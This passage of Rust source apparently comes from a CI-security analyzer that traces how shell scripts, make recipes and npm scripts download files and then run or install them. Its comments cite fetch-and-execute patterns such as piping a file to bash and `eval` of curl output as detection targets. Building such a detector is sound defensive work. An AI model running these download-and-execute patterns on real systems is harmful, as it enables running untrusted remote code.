    // -- files of the repository --------------------------------------------------------------

    /// The directory of the file whose commands are being evaluated.
    fn here(&self) -> &str {
        let file = self.file.as_ref().unwrap_or(&self.home);
        file.rsplit_once('/').map_or("", |(d, _)| d)
    }

    fn repo_file(&self, text: &str) -> Option<String> {
        self.spend(0);
        let paths = self.paths(text);
        let mut found = paths
            .iter()
            .rev()
            .filter_map(|p| self.repo.resolve(p, self.here()));
        found.next().map(str::to_string)
    }

    /// `cat scripts/x.txt | bash` and `cp scripts/x.txt y; bash y` run a repository file
    /// without naming it. Follow its content like a download.
    fn repo_content(&mut self, text: &str) -> Option<usize> {
        let path = self.repo_file(text)?;
        Some(self.local(Local::File(path)))
    }

    fn local(&mut self, local: Local) -> usize {
        self.spend(self.known.list.len());
        let same = |d: &Download| d.local.as_ref() == Some(&local);
        if let Some(id) = self.known.list.iter().position(same) {
            return id;
        }
        self.known.list.push(Download {
            url: None,
            line: None,
            written: usize::MAX,
            others: Vec::new(),
            origin: Origin::default(),
            local: Some(local),
        });
        self.known.list.len() - 1
    }

    /// Continue in a script of the repository. `source`: in this shell, not a new one.
    fn repo_script(
        &mut self,
        path: &str,
        with: &str,
        args: &[&str],
        source: bool,
        depth: usize,
        stdin: Option<usize>,
    ) -> Option<usize> {
        self.known.called.insert(Called::File {
            path: path.to_string(),
            with: with.to_string(),
        });
        let repo = self.repo.clone();
        let text = repo.get(path)?;
        let other = text.lines().next().is_some_and(|l| l.starts_with("#!"))
            || path.rsplit('/').next().is_some_and(|n| n.contains('.'));
        if !(SHELLS.contains(&with) || with.is_empty() && (!other || super::is_shell(path, text))) {
            return None;
        }
        let given: Vec<String> = args.iter().map(|a| self.expand(a)).collect();
        // A sourced script without arguments sees those of its caller.
        let given = (!source || !given.is_empty()).then_some(given);
        let unit = Unit::Script(path.to_string());
        let commands = [(1, text.to_string())];
        self.enter(path, unit, given, &commands, source, depth, stdin)
    }

    /// `make tools`, `npm run build`: continue in the commands behind the name.
    fn repo_commands(&mut self, name: &str, args: &[&str], depth: usize) {
        let repo = self.repo.clone();
        let value = |flags: &[&str]| {
            args.iter().enumerate().find_map(|(i, a)| {
                let joined = flags.iter().find_map(|f| a.strip_prefix(f));
                match joined {
                    Some("") => args.get(i + 1).copied(),
                    Some(v) => Some(v.trim_start_matches('=')),
                    None => None,
                }
            })
        };
        match name {
            "make" | "gmake" => {
                let dir = value(&["--directory", "-C"]).unwrap_or(".");
                let file = value(&["--makefile", "--file", "-f"]);
                let mut variables = HashMap::new();
                let mut targets = Vec::new();
                for a in args {
                    match a.split_once('=') {
                        Some((k, v)) if !a.starts_with('-') => {
                            variables.insert(k.to_string(), self.expand(v));
                        }
                        _ if a.starts_with('-') || *a == dir || Some(*a) == file => {}
                        _ => targets.push(*a),
                    }
                }
                let dir = self.path(dir);
                if let Some((path, found)) = repo.make(&dir, file, &targets, &variables) {
                    let cwd = std::mem::replace(&mut self.st.cwd, dir);
                    self.enter(
                        path,
                        Unit::Make(path.into()),
                        None,
                        &found,
                        false,
                        depth,
                        None,
                    );
                    self.st.cwd = cwd;
                }
            }
            "npm" | "pnpm" | "yarn" | "bun" => {
                let mut words = args.iter().filter(|a| !a.starts_with('-'));
                let script = match words.next() {
                    Some(&("run" | "run-script")) => words.next(),
                    Some(s) if name != "npm" || matches!(*s, "test" | "start" | "stop") => Some(s),
                    _ => None,
                };
                let Some(script) = script else { return };
                let dir = value(&["--prefix", "--cwd", "--dir", "-C"]).unwrap_or(".");
                let dir = self.path(dir);
                if let Some((path, found)) = repo.npm_script(&dir, script) {
                    self.known.called.insert(Called::Npm {
                        path: path.to_string(),
                        script: script.to_string(),
                    });
                    let home = path.rsplit_once('/').map_or("", |(d, _)| d).to_string();
                    let cwd = std::mem::replace(&mut self.st.cwd, home);
                    self.enter(
                        path,
                        Unit::Npm(path.into()),
                        None,
                        &found,
                        false,
                        depth,
                        None,
                    );
                    self.st.cwd = cwd;
                }
            }
            _ => {}
        }
    }

    /// Evaluate commands of another file, each group in its own shell unless `source`.
    #[allow(clippy::too_many_arguments)]
    fn enter(
        &mut self,
        path: &str,
        unit: Unit,
        given: Option<Vec<String>>,
        commands: &[(usize, String)],
        source: bool,
        depth: usize,
        stdin: Option<usize>,
    ) -> Option<usize> {
        let name = format!("{unit:?} {path}");
        let key = Call {
            function: format!("{name} {}", commands.first().map_or(0, |c| c.0)),
            args: given.clone().unwrap_or_default(),
            cwd: self.st.cwd.clone(),
            stdin,
        };
        let learned = self.learned;
        // Sourcing a file again can reset variables, which matters only close to the top.
        let nested = !source || self.calls.len() > 2;
        let same = self.memo.get(&key).filter(|(before, _)| *before == learned);
        if let Some((_, out)) = same.filter(|_| nested) {
            return *out;
        }
        let recursive = self.calls.iter().filter(|c| **c == name).count() > 1;
        if recursive || self.calls.len() >= MAX_CALLS || depth >= MAX_DEPTH {
            return None;
        }
        self.spend(commands.iter().map(|(_, c)| c.len()).sum());
        let saved = (!source).then(|| (self.save(), std::mem::take(&mut self.functions)));
        let outer = (
            self.file.replace(path.to_string()),
            std::mem::replace(&mut self.file_depth, depth + 1),
            self.first_line,
            self.written,
        );
        let first = self.call.is_none();
        if first {
            self.call = Some(unit);
        }
        self.calls.push(name);
        let mut out = None;
        for (line, text) in commands {
            self.first_line = line.saturating_sub(1);
            let cwd = self.st.cwd.clone();
            out = self
                .script_with(text, given.as_deref(), depth + 1, stdin)
                .or(out);
            if !source {
                self.st.cwd = cwd;
            }
        }
        self.calls.pop();
        if first {
            self.call = None;
        }
        (self.file, self.file_depth, self.first_line, self.written) = outer;
        if let Some((state, functions)) = saved {
            self.st = state;
            self.functions = functions;
        }
        self.memo.insert(key, (learned, out));
        out
    }

    fn origin(&self) -> Origin {
        Origin {
            place: self.file.clone().map(|f| (f, self.written + 1)),
            call: self.call.clone(),
        }
    }

    /// Does this called file download and run `url` whoever calls it?
    fn alone(&self, call: &Option<Unit>, url: &Option<String>) -> bool {
        let found = |key: &str, commands: &dyn Fn() -> Vec<String>, file: &str| {
            self.repo.remember(key, || {
                let ctx = ShellContext::in_file(&self.repo, file);
                let mut known = Downloads::default();
                let mut urls = HashSet::new();
                // With unknown arguments, and without any, when defaults apply.
                for args in [None, Some(Vec::new())] {
                    known.reported.clear();
                    for text in commands() {
                        let mut flow = Flow::new(&mut known, &ctx);
                        flow.everything = true;
                        flow.args.clone_from(&args);
                        urls.extend(flow.run(&text).0.into_iter().filter_map(|r| r.url));
                    }
                }
                urls
            })
        };
        let urls = match call {
            Some(Unit::Script(p)) => {
                let text = || vec![self.repo.get(p).unwrap_or_default().to_string()];
                found(p, &text, p)
            }
            Some(Unit::Make(p)) => {
                let recipes = || {
                    let text = self.repo.get(p).unwrap_or_default();
                    let (rules, _) = crate::analyzers::hooks::make_rules(text, &HashMap::new());
                    let all = rules.into_iter().flat_map(|r| r.recipes);
                    all.map(|(_, c)| c).collect()
                };
                found(p, &recipes, p)
            }
            Some(Unit::Npm(p)) => found(p, &|| self.repo.npm_commands(p), p),
            None => return false,
        };
        // The same place with another version or platform is still what the file does.
        let site = super::site;
        url.as_ref().is_some_and(|u| {
            urls.contains(u) || site(u).is_some_and(|s| urls.iter().any(|o| site(o) == Some(s)))
        })
    }

    // -- functions and variables ----------------------------------------------------------

    fn call(
        &mut self,
        name: &str,
        bodies: &[Function],
        args: &[&str],
        depth: usize,
        stdin: Option<usize>,
    ) -> Option<usize> {
        let recursive = self.calls.iter().filter(|c| *c == name).count() > 1;
        if recursive || self.calls.len() >= MAX_CALLS {
            return None;
        }
        self.called.insert(name.to_string());
        let given: Vec<String> = args.iter().map(|a| self.expand(a)).collect();
        let key = Call {
            function: name.to_string(),
            args: given.clone(),
            cwd: self.st.cwd.clone(),
            stdin,
        };
        let learned = self.learned;
        if let Some((before, out)) = self.memo.get(&key)
            && *before == learned
        {
            return *out;
        }
        self.calls.push(name.to_string());
        let mut out = None;
        for f in bodies {
            self.spend(f.body.iter().map(|p| p.end.saturating_sub(p.start)).sum());
            if self.budget.get() == 0 {
                break;
            }
            let bound: Vec<Pipeline> = f.body.iter().map(|p| bind(p, &given)).collect();
            let file = std::mem::replace(&mut self.file, f.file.clone());
            let file_depth = std::mem::replace(&mut self.file_depth, depth);
            out = self.list(&bound, depth, stdin).or(out);
            (self.file, self.file_depth) = (file, file_depth);
        }
        self.calls.pop();
        self.memo.insert(key, (learned, out));
        out
    }

    /// Evaluate a `$(…)`; its variables and directory changes stay inside.
    fn sub(&mut self, text: &str, depth: usize) -> Option<usize> {
        let saved = self.save();
        let out = self.script(text, depth + 1, None);
        self.st = saved;
        out
    }

    /// `conditional`: the assignment may not happen, so earlier values stay possible.
    fn assign(&mut self, w: &Word, conditional: bool, depth: usize) {
        let Some((name, value)) = w.text.split_once('=') else {
            return;
        };
        let appends = name.ends_with('+');
        let name = name.trim_end_matches('+').to_string();
        if name == "PATH" {
            for dir in value.split(':') {
                if let Some(id) = self.taint_in(dir) {
                    self.mark(id, Use::Installed, &w.text);
                }
            }
            return;
        }
        let mut taint = self.whole_var(value);
        for s in &w.subs {
            // Content (`X=$(curl …)`), or a path found in a downloaded directory
            // (`X=$(find "$DIR" -name tool)`).
            taint = self
                .sub(s, depth)
                .or_else(|| self.mentions(s, depth))
                .or(taint);
        }
        match taint {
            Some(id) => {
                if self.st.tainted.insert(name.clone(), id) != Some(id) {
                    self.learned += 1;
                }
            }
            None if conditional || appends => {}
            None => {
                self.st.tainted.remove(&name);
            }
        }
        let dir = self.known_dirs(value);
        let mut new = if w.subs.is_empty() || !dir.contains(['(', '`']) {
            self.expansions(&dir)
        } else {
            // Unknown until run time: the variable stands for itself.
            vec![format!("${name}")]
        };
        if appends {
            let unknown = [format!("${name}")];
            let old = self.st.vars.get(&name).map_or(&unknown[..], Vec::as_slice);
            let joined = old
                .iter()
                .flat_map(|o| new.iter().map(move |n| format!("{o}{n}")));
            new = joined.filter(|v| v.len() <= MAX_VALUE).collect();
            new.drain(..new.len().saturating_sub(MAX_VALUES));
        }
        for v in &new {
            if self.seen_values.insert((name.clone(), v.clone())) {
                self.learned += 1;
            }
        }
        if conditional && let Some(old) = self.st.vars.get(&name) {
            let mut all: Vec<String> = old.iter().filter(|v| !new.contains(v)).cloned().collect();
            all.append(&mut new);
            new = all.split_off(all.len().saturating_sub(MAX_VALUES));
        }
        self.st.vars.insert(name, new);
    }

    /// Replace variables with their values. Unknown ones become `$NAME`, however they were
    /// written, so that the same path always has the same spelling.
    fn expand(&self, text: &str) -> String {
        self.expand_with(text, None)
    }

    /// Replace the usual ways to write the directory of the script or the top of the
    /// repository.
    fn known_dirs<'t>(&self, text: &'t str) -> std::borrow::Cow<'t, str> {
        let hints = ["dirname", "%/*", "--show-toplevel"];
        if !hints.iter().any(|h| text.contains(h)) {
            return text.into();
        }
        let here = format!("$GITHUB_WORKSPACE/{}", self.here());
        let text = SCRIPT_DIR.replace_all(text, regex::NoExpand(here.trim_end_matches('/')));
        let text = TOP_DIR.replace_all(&text, regex::NoExpand("$GITHUB_WORKSPACE"));
        CD_PWD.replace_all(&text, "$1").into_owned().into()
    }

    /// Every value this text can have, the most recent last. One variable at a time takes
    /// its other values, which keeps the number small.
    fn expansions(&self, text: &str) -> Vec<String> {
        let mut out: Vec<String> = Vec::new();
        if text.contains('$') {
            for c in PARAM.captures_iter(text).take(MAX_VALUES) {
                let name = c.get(1).or(c.get(4)).map_or("", |m| m.as_str());
                let values = self.st.vars.get(name).map_or(&[][..], Vec::as_slice);
                for other in values.iter().rev().skip(1) {
                    out.push(self.expand_with(text, Some((name, other))));
                }
            }
        }
        out.truncate(MAX_VALUES - 1);
        let current = self.expand(text);
        out.retain(|v| *v != current);
        out.push(current);
        out
    }

    fn expand_with(&self, text: &str, choice: Option<(&str, &String)>) -> String {
        if !text.contains('$') {
            return text.to_string();
        }
        if text.len() > 4 * MAX_VALUE {
            return String::new();
        }
        let text = &self.known_dirs(text);
        PARAM
            .replace_all(text, |c: &regex::Captures| {
                let name = c.get(1).or(c.get(4)).map_or("", |m| m.as_str());
                let op = c.get(2).map_or("", |m| m.as_str());
                let arg = c.get(3).map_or("", |m| m.as_str());
                let value = match choice {
                    Some((chosen, v)) if chosen == name => Some(v),
                    _ => self.st.vars.get(name).and_then(|v| v.last()),
                };
                match (op, value) {
                    (":-" | "-" | ":=" | "=", None) => arg.to_string(),
                    ("##", Some(v)) if arg == "*/" => basename(v),
                    ("%", Some(v)) if arg == "/*" => {
                        v.rsplit_once('/').map_or("", |(d, _)| d).to_string()
                    }
                    ("%" | "%%", Some(v)) if !arg.contains(['*', '?', '[']) => {
                        v.strip_suffix(arg).unwrap_or(v).to_string()
                    }
                    ("#" | "##", Some(v)) if !arg.contains(['*', '?', '[']) => {
                        v.strip_prefix(arg).unwrap_or(v).to_string()
                    }
                    ("" | ":-" | "-" | ":=" | "=" | ":?" | "?", Some(v)) => v.clone(),
                    ("" | ":?" | "?", None) => format!("${name}"),
                    _ => format!("${{{name}{op}{arg}}}"),
                }
            })
            .chars()
            .take(MAX_VALUE)
            .collect()
    }

    /// A path as a key: variables filled in, relative to the current directory.
    fn path(&self, text: &str) -> String {
        self.locate(&self.expand(text))
    }

    /// Every place this path can be.
    fn paths(&self, text: &str) -> Vec<String> {
        let all = self.expansions(text);
        all.iter().map(|p| self.locate(p)).collect()
    }

    fn locate(&self, p: &str) -> String {
        let p = p.trim_end_matches('/');
        let home = self.home.rsplit_once('/').map_or("", |(d, _)| d);
        for (name, dir) in [
            ("$GITHUB_ACTION_PATH", home),
            ("$PWD", self.st.cwd.as_str()),
            ("$(pwd)", self.st.cwd.as_str()),
            ("$GITHUB_WORKSPACE", ""),
        ] {
            match p.strip_prefix(name) {
                Some("") => return dir.to_string(),
                Some(rest) if rest.starts_with('/') && dir.is_empty() => return clean(&rest[1..]),
                Some(rest) if rest.starts_with('/') => return clean(&format!("{dir}{rest}")),
                _ => {}
            }
        }
        let absolute = p.starts_with(['/', '~', '$', '`']);
        let full = if absolute || self.st.cwd.is_empty() {
            p.to_string()
        } else {
            format!("{}/{p}", self.st.cwd)
        };
        clean(&full)
    }

    fn whole_var(&self, text: &str) -> Option<usize> {
        let m = ONLY_VAR.captures(text)?;
        if m.get(0)?.end() != text.len() {
            // `$DIR/bin/tool`, where `$DIR` was found inside a downloaded directory.
            if !text[m.get(0)?.end()..].starts_with('/') {
                return None;
            }
        }
        self.st.tainted.get(m.get(1)?.as_str()).copied()
    }

    /// Code that starts with a variable holding downloaded text: `eval "$X"`.
    fn leading_var(&self, code: &str) -> Option<usize> {
        let m = ONLY_VAR.captures(code.trim_start())?;
        self.st.tainted.get(m.get(1)?.as_str()).copied()
    }

    /// The download a word's content comes from: a file, a variable or a `$(…)`.
    fn content_of(&mut self, text: &str, depth: usize) -> Option<usize> {
        if let Some(inner) = text
            .strip_prefix("<(")
            .or_else(|| text.strip_prefix("$("))
            .and_then(|t| t.strip_suffix(')'))
        {
            return self.sub(inner, depth);
        }
        self.taint_of_path(text)
    }

    fn taint_of_path(&self, text: &str) -> Option<usize> {
        self.downloads_at(text).pop()
    }

    /// The downloads this path can be, the most likely one last.
    fn downloads_at(&self, text: &str) -> Vec<usize> {
        let files = if text.contains(['*', '?']) {
            self.known.files.len()
        } else {
            0
        };
        self.spend(self.known.patterns.len() + files);
        let paths = self.paths(text);
        let mut ids: Vec<usize> = paths.iter().filter_map(|p| self.known.lookup(p)).collect();
        ids.extend(self.whole_var(text));
        ids
    }

    /// Is this argument a file or directory, rather than a plain word?
    fn names_file(&self, text: &str) -> bool {
        path_like(text) || self.known.knows(&self.path(text))
    }

    /// A download whose file or directory is named in this script text, which may print
    /// its path: `$(find "$DIR" -name tool)`.
    fn mentions(&self, script: &str, depth: usize) -> Option<usize> {
        if depth > MAX_DEPTH {
            return None;
        }
        let (pls, _, _) = lex(script);
        pls.iter()
            .flat_map(|p| &p.elems)
            .filter(|c| view(c).is_some_and(|v| !matches!(v.name.as_str(), "curl" | "wget")))
            .flat_map(|c| c.words.iter().skip(1))
            .find_map(|w| {
                self.names_file(&w.text)
                    .then(|| self.taint_of_path(&w.text))
                    .flatten()
                    .or_else(|| w.subs.iter().find_map(|s| self.mentions(s, depth + 1)))
            })
    }

    // -- downloads --------------------------------------------------------------------------

    /// Remember a download. One entry per address, when the variables in it can have
    /// several values; the most recent is returned and the others are linked to it.
    fn download(&mut self, url: &str) -> usize {
        let mut previous = None;
        let mut id = 0;
        for url in self.expansions(url) {
            id = self.add_download(&url);
            if self.known.link(id, previous) {
                self.learned += 1;
            }
            previous = Some(id);
        }
        id
    }

    fn add_download(&mut self, url: &str) -> usize {
        let url = (!url.is_empty()).then(|| url.to_string());
        let line = Some(self.line);
        self.spend(self.known.list.len());
        let mut list = self.known.list.iter().enumerate().rev();
        if let Some((id, _)) = list.find(|(_, d)| d.line == line && d.url == url) {
            return id;
        }
        self.known.list.push(Download {
            url,
            line,
            written: if self.file.is_none() {
                self.written
            } else {
                usize::MAX
            },
            others: Vec::new(),
            origin: self.origin(),
            local: None,
        });
        self.known.list.len() - 1
    }

    /// Output or a copy is written to this path.
    fn save_as(&mut self, path: &str, id: usize) {
        for p in self.paths(path) {
            self.add_file(&p, id);
        }
    }

    fn add_file(&mut self, path: &str, id: usize) {
        self.learned += usize::from(self.known.add_file(path, id));
    }

    fn add_dir(&mut self, path: &str, id: usize) {
        self.learned += usize::from(self.known.add_dir(path, id));
    }

    fn join(&self, dir: &str, name: &str) -> String {
        if dir.is_empty() {
            self.path(name)
        } else {
            clean(&format!("{}/{name}", self.path(dir)))
        }
    }

    /// `curl`, `wget`, `aria2c`: records saved files; returns a download that is printed.
    fn fetch(&mut self, tool: &str, args: &[&str]) -> Option<usize> {
        let mut req = Request {
            by_name: tool != "curl",
            ..Default::default()
        };
        let mut i = 0;
        while i < args.len() {
            let a = args[i];
            i += 1;
            let mut next = || {
                i += 1;
                args.get(i - 1).map_or("", |v| *v).to_string()
            };
            if let Some(long) = a.strip_prefix("--") {
                let (flag, inline) = match long.split_once('=') {
                    Some((f, v)) => (f, Some(v.to_string())),
                    None => (long, None),
                };
                match flag {
                    "output" | "output-document" | "out" => {
                        req.outputs.push(inline.unwrap_or_else(next));
                    }
                    "output-dir" | "directory-prefix" | "dir" => {
                        req.dir = inline.unwrap_or_else(next);
                    }
                    "url" => req.urls.push(inline.unwrap_or_else(next)),
                    "remote-name" | "remote-name-all" => req.by_name = true,
                    _ if inline.is_none() && LONG_WITH_VALUE.contains(&flag) => {
                        next();
                    }
                    _ => {}
                }
            } else if a.len() > 1 && a.starts_with('-') && !WGET_WORDS.contains(&a) {
                let with_value = match tool {
                    "curl" => "odFTHXuAeEbcCKrwyYzmxUtQP",
                    "wget" => "OPoaeUTtwQiBlARDIX",
                    _ => "odxsjk",
                };
                for (k, c) in a.char_indices().skip(1) {
                    if with_value.contains(c) {
                        let rest = &a[k + c.len_utf8()..];
                        let v = if rest.is_empty() {
                            next()
                        } else {
                            rest.to_string()
                        };
                        match (tool, c) {
                            ("curl" | "aria2c", 'o') | ("wget", 'O') => req.outputs.push(v),
                            ("wget", 'P') | ("aria2c", 'd') => req.dir = v,
                            _ => {}
                        }
                        break;
                    }
                    if tool == "curl" && c == 'O' {
                        req.by_name = true;
                    }
                }
            } else {
                req.urls.push(a.to_string());
            }
        }
        // `"${HEADERS[@]}"` and the like are options, not addresses.
        if req.urls.iter().any(|u| looks_like_url(&self.expand(u))) {
            req.urls.retain(|u| looks_like_url(&self.expand(u)));
        } else {
            req.urls.retain(|u| !u.contains('['));
        }
        let mut printed = None;
        for (n, url) in req.urls.iter().enumerate() {
            let id = self.download(url);
            let out = match tool {
                "wget" => req.outputs.first(),
                _ => req.outputs.get(n),
            };
            match out.map(String::as_str) {
                Some("-" | "/dev/stdout") => printed = Some(id),
                Some(o) if req.dir.is_empty() => self.save_as(o, id),
                Some(o) => self.save_as(&format!("{}/{o}", req.dir), id),
                None if req.by_name => {
                    for u in self.expansions(url) {
                        let p = self.join(&req.dir, &url_file_name(&u));
                        self.add_file(&p, id);
                    }
                }
                None => printed = Some(id),
            }
        }
        printed
    }

    /// `Invoke-WebRequest -Uri URL -OutFile FILE`.
    fn ps_fetch(&mut self, args: &[&str]) -> Option<usize> {
        let url = args.iter().find(|a| looks_like_url(&self.expand(a)));
        let url = url.or_else(|| args.iter().find(|a| a.starts_with('$')))?;
        let id = self.download(url);
        let out = args
            .windows(2)
            .find(|w| w[0].to_ascii_lowercase().starts_with("-outf"))
            .map(|w| self.path(w[1]));
        let Some(out) = out else { return Some(id) };
        // `.\tool.exe` reaches us as `.tool.exe`: `\` is an escape in other shells.
        self.add_file(&format!(".{out}"), id);
        self.add_file(&out, id);
        None
    }

    /// `gh release download -R owner/repo …`. Without `-R` or `GH_REPO` the files come from
    /// this repository's own releases, which a pull request cannot change.
    fn gh_release(&mut self, args: &[&str]) -> Option<usize> {
        let opt = |long: &str, short: &str| {
            args.iter().enumerate().find_map(|(i, a)| {
                if *a == long || *a == short {
                    args.get(i + 1).map(|v| v.to_string())
                } else {
                    a.strip_prefix(long)
                        .and_then(|r| r.strip_prefix('='))
                        .map(str::to_string)
                }
            })
        };
        let from_env = || self.st.vars.get("GH_REPO")?.last().cloned();
        let repo = opt("--repo", "-R").or_else(from_env)?;
        let id = self.download(&format!("https://github.com/{repo}/releases"));
        let dir = opt("--dir", "-D").unwrap_or_default();
        match (opt("--output", "-O"), opt("--pattern", "-p")) {
            (Some(o), _) if o == "-" => return Some(id),
            (Some(o), _) => {
                let p = self.path(&o);
                self.add_file(&p, id);
            }
            (None, Some(pattern)) => {
                let p = self.join(&dir, &pattern);
                self.add_file(&p, id);
            }
            (None, None) => {
                let p = self.path(&dir);
                self.add_dir(&p, id);
            }
        }
        None
    }

    fn git_clone(&mut self, args: &[&str]) {
        const WITH_VALUE: &[&str] = &[
            "-b",
            "--branch",
            "--depth",
            "-c",
            "--config",
            "-o",
            "--origin",
            "--reference",
            "-j",
            "--jobs",
            "--filter",
            "--template",
            "--separate-git-dir",
            "--shallow-since",
        ];
        let Some(at) = args.iter().position(|a| *a == "clone") else {
            return;
        };
        let mut positional = Vec::new();
        let mut rest = args[at + 1..].iter();
        while let Some(a) = rest.next() {
            if WITH_VALUE.contains(a) {
                rest.next();
            } else if !a.starts_with('-') {
                positional.push(*a);
            }
        }
        let Some(url) = positional.first() else {
            return;
        };
        let expanded = self.expand(url);
        // A copy of the repository under review, or of a local directory.
        if OWN_REPOSITORY.is_match(&expanded) || !expanded.contains([':', '$']) {
            return;
        }
        let dir = match positional.get(1) {
            Some(d) => self.path(d),
            None => {
                // `https://host/owner/name.git` or `host:name`.
                let name = url_file_name(&expanded);
                let name = name.rsplit(':').next().unwrap_or(&name);
                self.path(name.trim_end_matches(".git"))
            }
        };
        let id = self.download(url);
        self.add_dir(&dir, id);
    }

    fn copy(&mut self, name: &str, args: &[&str], shown: &str) {
        let mut paths = Vec::new();
        let mut target = None;
        let mut mode = None;
        let mut recursive = name == "mv" || name == "rsync";
        let mut it = args.iter();
        while let Some(a) = it.next() {
            match *a {
                "-t" | "--target-directory" => target = it.next().copied(),
                "-m" | "--mode" => mode = it.next().copied(),
                "-o" | "-g" | "-S" if name == "install" => {
                    it.next();
                }
                _ if a.starts_with("--mode=") => mode = a.strip_prefix("--mode="),
                _ if a.starts_with("-m") && name == "install" => mode = a.strip_prefix("-m"),
                _ if a.starts_with('-') => {
                    recursive |= !a.starts_with("--") && a.contains(['r', 'R', 'a']);
                }
                _ => paths.push(*a),
            }
        }
        let to_dir = target.is_some();
        let Some(dst) = target.or_else(|| paths.pop()) else {
            return;
        };
        let dst_path = self.path(dst);
        for src in paths {
            let Some(id) = self.taint_of_path(src).or_else(|| self.repo_content(src)) else {
                continue;
            };
            let src_path = self.path(src);
            let inside = clean(&format!("{dst_path}/{}", basename(&src_path)));
            if !to_dir && !dst.ends_with('/') {
                self.save_as(dst, id);
            }
            self.add_file(&inside, id);
            let from_dir = !self.known.files.contains_key(&src_path);
            if recursive && from_dir {
                self.add_dir(&inside, id);
                if !to_dir && !dst_path.is_empty() && !is_program_dir(&dst_path) {
                    self.add_dir(&dst_path, id);
                }
            }
            let parent = dst_path.rsplit_once('/').map_or("", |(d, _)| d);
            let installs = name == "install" && mode.is_none_or(makes_executable);
            if installs || is_program_dir(&dst_path) || is_program_dir(parent) {
                self.mark(id, Use::Installed, shown);
            }
        }
    }

    fn unpack(
        &mut self,
        name: &str,
        args: &[&str],
        stdin: Option<usize>,
        shown: &str,
    ) -> Option<usize> {
        let mut archive: Option<String> = None;
        let mut dir = String::new();
        let mut members: Vec<&str> = Vec::new();
        let mut print = false;
        let mut i = 0;
        let tar = matches!(name, "tar" | "bsdtar");
        while i < args.len() {
            let a = args[i];
            let first = i == 0;
            i += 1;
            let mut next = || {
                i += 1;
                args.get(i - 1).map_or("", |v| *v).to_string()
            };
            if let Some(long) = a.strip_prefix("--") {
                let (flag, inline) = match long.split_once('=') {
                    Some((f, v)) => (f, Some(v.to_string())),
                    None => (long, None),
                };
                match flag {
                    "file" => archive = Some(inline.unwrap_or_else(next)),
                    "directory" | "cd" => dir = inline.unwrap_or_else(next),
                    "create" | "list" => return None,
                    "to-stdout" => print = true,
                    "strip-components" | "exclude" | "transform" | "use-compress-program"
                        if inline.is_none() =>
                    {
                        next();
                    }
                    _ => {}
                }
            } else if tar && (a.starts_with('-') || (first && !a.contains(['.', '/', '$']))) {
                let letters = a.trim_start_matches('-');
                for (k, c) in letters.char_indices() {
                    match c {
                        'c' | 't' => return None,
                        'O' => print = true,
                        'f' | 'C' | 'I' | 'X' => {
                            let rest = &letters[k + 1..];
                            // `-xzf FILE`, `-fFILE`, and the old `xzf FILE`.
                            let v = if rest.is_empty() || !a.starts_with('-') {
                                next()
                            } else {
                                rest.to_string()
                            };
                            match c {
                                'f' => archive = Some(v),
                                'C' => dir = v,
                                _ => {}
                            }
                            if !rest.is_empty() && a.starts_with('-') {
                                break;
                            }
                        }
                        _ => {}
                    }
                }
            } else if name == "unzip" && a == "-d" {
                dir = next();
            } else if name == "unzip" && a == "-x" {
                break;
            } else if matches!(name, "7z" | "7za") && a.starts_with("-o") {
                dir = a[2..].to_string();
            } else if a.starts_with('-') {
                print |= name == "unzip" && a.contains('p');
            } else if !tar && archive.is_none() {
                // `7z x FILE` and `ar x FILE` have a command word first.
                if name == "unzip" || !first {
                    archive = Some(a.to_string());
                }
            } else {
                members.push(a);
            }
        }
        let id = match archive.as_deref() {
            None | Some("-" | "/dev/stdin") => stdin,
            Some(f) => self.content_of(f, 0),
        }?;
        if print {
            return Some(id);
        }
        let dest = self.path(&dir);
        let root = self.expand(&dir) == "/";
        if members.is_empty() {
            if !is_program_dir(&dest) && !root {
                for dest in self.paths(&dir) {
                    self.add_dir(&dest, id);
                }
            }
        } else {
            for m in members {
                for name in [m.to_string(), basename(m)] {
                    let p = self.join(&dir, &name);
                    self.add_file(&p, id);
                }
            }
        }
        if root || is_program_dir(&dest) || is_system_prefix(&dest) {
            self.mark(id, Use::Installed, shown);
        }
        None
    }

    /// `gunzip tool.gz` leaves `tool`.
    fn decompress(&mut self, args: &[&str]) {
        for a in args.iter().filter(|a| !a.starts_with('-')) {
            let p = self.path(a);
            if let Some(id) = self.known.lookup(&p) {
                for ext in [".gz", ".xz", ".bz2", ".zst", ".tgz"] {
                    if let Some(stem) = p.strip_suffix(ext) {
                        self.add_file(stem, id);
                    }
                }
            }
        }
    }

    // -- uses -------------------------------------------------------------------------------

    fn use_path(&mut self, text: &str, how: Use, shown: &str) {
        for id in self.downloads_at(text) {
            self.mark(id, how, shown);
        }
    }

    /// A download that this directory is, or that was saved in it.
    fn taint_in(&self, dir: &str) -> Option<usize> {
        self.spend(self.known.files.len());
        let p = self.path(dir);
        self.taint_of_path(dir).or_else(|| {
            let saved = self.known.files.iter().filter(|(f, _)| under(f, &p));
            saved.map(|(_, id)| *id).max().filter(|_| !p.is_empty())
        })
    }

    fn mark(&mut self, id: usize, how: Use, shown: &str) {
        let mut todo = vec![id];
        let mut files = HashSet::new();
        while let Some(id) = todo.pop() {
            let d = &self.known.list[id];
            if let Some(local) = &d.local {
                if files.insert(id) {
                    if how == Use::Run && !self.run_next.contains(local) {
                        self.run_next.push(local.clone());
                    }
                    todo.extend(&d.others);
                }
                continue;
            }
            let joined = d.origin.call.is_none() || d.origin.call != self.call;
            let known = self.uses.get(&id).map(|u| (u.joined, u.how));
            if known.is_some_and(|k| k >= (joined, how)) {
                continue;
            }
            let used = Used {
                joined,
                how,
                origin: self.origin(),
                line: self.line,
                command: shown.to_string(),
            };
            self.uses.insert(id, used);
            todo.extend(&self.known.list[id].others);
        }
    }
}

#[derive(Default)]
struct Request {
    urls: Vec<String>,
    outputs: Vec<String>,
    dir: String,
    /// Saved under the name in the URL (`curl -O`, `wget`).
    by_name: bool,
}

/// Options of `curl` and `wget` whose value is the next word.
const LONG_WITH_VALUE: &[&str] = &[
    "user",
    "user-agent",
    "referer",
    "cookie",
    "cookie-jar",
    "max-time",
    "connect-timeout",
    "retry",
    "retry-delay",
    "retry-max-time",
    "proto",
    "proto-redir",
    "cacert",
    "cert",
    "key",
    "write-out",
    "limit-rate",
    "resolve",
    "connect-to",
    "proxy",
    "max-filesize",
    "range",
    "interface",
    "dns-servers",
    "config",
    "variable",
    "oauth2-bearer",
    "proxy-user",
    "aws-sigv4",
    "unix-socket",
    "expect100-timeout",
    "data",
    "data-binary",
    "data-raw",
    "data-ascii",
    "json",
    "data-urlencode",
    "form",
    "form-string",
    "upload-file",
    "header",
    "request",
    "dump-header",
    "stderr",
    "trace",
    "trace-ascii",
    "ciphers",
    "tries",
    "timeout",
    "wait",
    "input-file",
